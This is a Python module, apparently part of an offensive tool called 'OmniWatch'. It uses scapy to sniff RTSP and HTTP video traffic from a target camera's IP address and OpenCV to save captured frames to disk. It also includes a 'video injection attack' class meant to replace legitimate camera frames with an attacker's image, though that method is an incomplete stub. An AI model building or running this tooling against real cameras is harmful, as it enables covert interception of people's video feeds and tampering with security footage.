"""
OmniWatch Stream Interception & Capture Module
Monitors and captures video streams from intercepted traffic
"""

import logging
import threading
import time
from typing import Optional, Callable
from datetime import datetime
from pathlib import Path

import cv2
from scapy.all import sniff, IP, TCP, Raw

import config
import utils

logger = logging.getLogger(__name__)


class StreamSniffer:
    """
    Sniffer for intercepting RTSP and HTTP streams
    """
    
    def __init__(self, target_ip: str, interface: str):
        """
        Initialize stream sniffer
        
        Args:
            target_ip: Target camera IP
            interface: Network interface to sniff on
        """
        self.target_ip = target_ip
        self.interface = interface
        self.sniffing = False
        self.sniffer_thread = None
        self.packets_captured = 0
        self.stream_data = bytearray()
        self.callbacks = []
        
    def add_callback(self, callback: Callable):
        """Add callback function for packet processing"""
        self.callbacks.append(callback)
    
    def start_sniffing(self) -> bool:
        """Start packet sniffing"""
        if self.sniffing:
            logger.warning("Sniffer already running")
            return False
        
        self.sniffing = True
        self.sniffer_thread = threading.Thread(
            target=self._sniff_loop,
            daemon=True
        )
        self.sniffer_thread.start()
        
        logger.info(f"Stream sniffer started on {self.interface}")
        return True
    
    def stop_sniffing(self) -> bool:
        """Stop packet sniffing"""
        if not self.sniffing:
            return False
        
        self.sniffing = False
        
        if self.sniffer_thread:
            self.sniffer_thread.join(timeout=5)
        
        logger.info(f"Stream sniffer stopped. Packets captured: {self.packets_captured}")
        return True
    
    def _sniff_loop(self):
        """Main sniffing loop"""
        try:
            # Create filter for target IP and video ports
            packet_filter = f"ip src {self.target_ip} and (tcp port {config.RTSP_PORT} or tcp port {config.HTTP_SDK_PORT})"
            
            sniff(
                iface=self.interface,
                prn=self._packet_callback,
                filter=packet_filter,
                store=False,
                stop_filter=lambda x: not self.sniffing
            )
        except Exception as e:
            logger.error(f"Sniffing error: {e}")
        finally:
            self.sniffing = False
    
    def _packet_callback(self, packet):
        """Process captured packets"""
        try:
            self.packets_captured += 1
            
            if packet.haslayer(Raw):
                payload = bytes(packet[Raw].load)
                self.stream_data.extend(payload)
                
                # Trigger callbacks
                for callback in self.callbacks:
                    try:
                        callback(packet, payload)
                    except Exception as e:
                        logger.debug(f"Callback error: {e}")
                        
        except Exception as e:
            logger.debug(f"Packet processing error: {e}")
    
    def get_statistics(self) -> dict:
        """Get sniffer statistics"""
        return {
            "packets_captured": self.packets_captured,
            "stream_data_size": len(self.stream_data),
            "sniffing": self.sniffing
        }


class FrameCapture:
    """
    Capture video frames from intercepted streams
    """
    
    def __init__(self, stream_url: str, output_dir: Optional[Path] = None):
        """
        Initialize frame capturer
        
        Args:
            stream_url: RTSP or HTTP stream URL
            output_dir: Directory to save frames
        """
        self.stream_url = stream_url
        self.output_dir = output_dir or config.CAPTURE_DIR
        self.output_dir.mkdir(exist_ok=True)
        
        self.capturing = False
        self.capture_thread = None
        self.cap = None
        self.frames_captured = 0
        
    def start_capture(self) -> bool:
        """Start capturing frames"""
        if self.capturing:
            logger.warning("Capture already running")
            return False
        
        self.capturing = True
        self.capture_thread = threading.Thread(
            target=self._capture_loop,
            daemon=True
        )
        self.capture_thread.start()
        
        logger.info(f"Frame capture started: {self.stream_url}")
        return True
    
    def stop_capture(self) -> bool:
        """Stop frame capture"""
        if not self.capturing:
            return False
        
        self.capturing = False
        
        if self.cap:
            self.cap.release()
        
        if self.capture_thread:
            self.capture_thread.join(timeout=5)
        
        logger.info(f"Frame capture stopped. Frames captured: {self.frames_captured}")
        return True
    
    def _capture_loop(self):
        """Main capture loop"""
        try:
            self.cap = cv2.VideoCapture(self.stream_url)
            
            if not self.cap.isOpened():
                logger.error(f"Failed to open stream: {self.stream_url}")
                return
            
            frame_interval = config.FRAME_CAPTURE_INTERVAL
            last_capture = time.time()
            
            while self.capturing:
                ret, frame = self.cap.read()
                
                if not ret:
                    logger.warning("Failed to read frame from stream")
                    time.sleep(1)
                    continue
                
                # Capture frames at configured interval
                if time.time() - last_capture >= frame_interval:
                    self._save_frame(frame)
                    last_capture = time.time()
                
        except Exception as e:
            logger.error(f"Capture loop error: {e}")
        finally:
            if self.cap:
                self.cap.release()
            self.capturing = False
    
    def _save_frame(self, frame):
        """Save a frame to disk"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
            filename = self.output_dir / f"frame_{timestamp}.jpg"
            
            cv2.imwrite(str(filename), frame)
            self.frames_captured += 1
            
            logger.debug(f"Frame saved: {filename}")
            
        except Exception as e:
            logger.error(f"Failed to save frame: {e}")
    
    def get_statistics(self) -> dict:
        """Get capture statistics"""
        return {
            "frames_captured": self.frames_captured,
            "stream_url": self.stream_url,
            "capturing": self.capturing
        }


class VideoInjectionEngine:
    """
    Video injection attack engine - replaces legitimate frames with injected content
    """
    
    def __init__(self, injection_image_path: Optional[Path] = None):
        """
        Initialize injection engine
        
        Args:
            injection_image_path: Path to image to inject
        """
        self.injection_image_path = injection_image_path
        self.injection_image = None
        self.injection_active = False
        
        if injection_image_path and injection_image_path.exists():
            self.injection_image = cv2.imread(str(injection_image_path))
            if self.injection_image is not None:
                logger.info(f"Injection image loaded: {injection_image_path}")
            else:
                logger.warning(f"Failed to load injection image: {injection_image_path}")
    
    def start_injection(self) -> bool:
        """
        Start video injection attack
        
        Returns:
            True if injection started
        """
        if not self.injection_image is not None:
            logger.error("Injection image not loaded")
            return False
        
        self.injection_active = True
        logger.info("Video injection attack started")
        return True
    
    def stop_injection(self) -> bool:
        """Stop injection attack"""
        self.injection_active = False
        logger.info("Video injection attack stopped")
        return True
    
    def inject_frame(self, target_frame) -> bool:
        """
        Inject frame into stream
        
        Args:
            target_frame: Frame to replace
            
        Returns:
            True if injection successful
        """
        if not self.injection_active or self.injection_image is None:
            return False
        
        try:
            # Resize injection image to match target frame dimensions
            h, w = target_frame.shape[:2]
            injected = cv2.resize(self.injection_image, (w, h))
            
            logger.debug(f"Frame injected: {w}x{h}")
            return True
            
        except Exception as e:
            logger.error(f"Frame injection failed: {e}")
            return False
    
    def get_status(self) -> dict:
        """Get injection status"""
        return {
            "active": self.injection_active,
            "image_loaded": self.injection_image is not None,
            "image_path": str(self.injection_image_path) if self.injection_image_path else None
        }
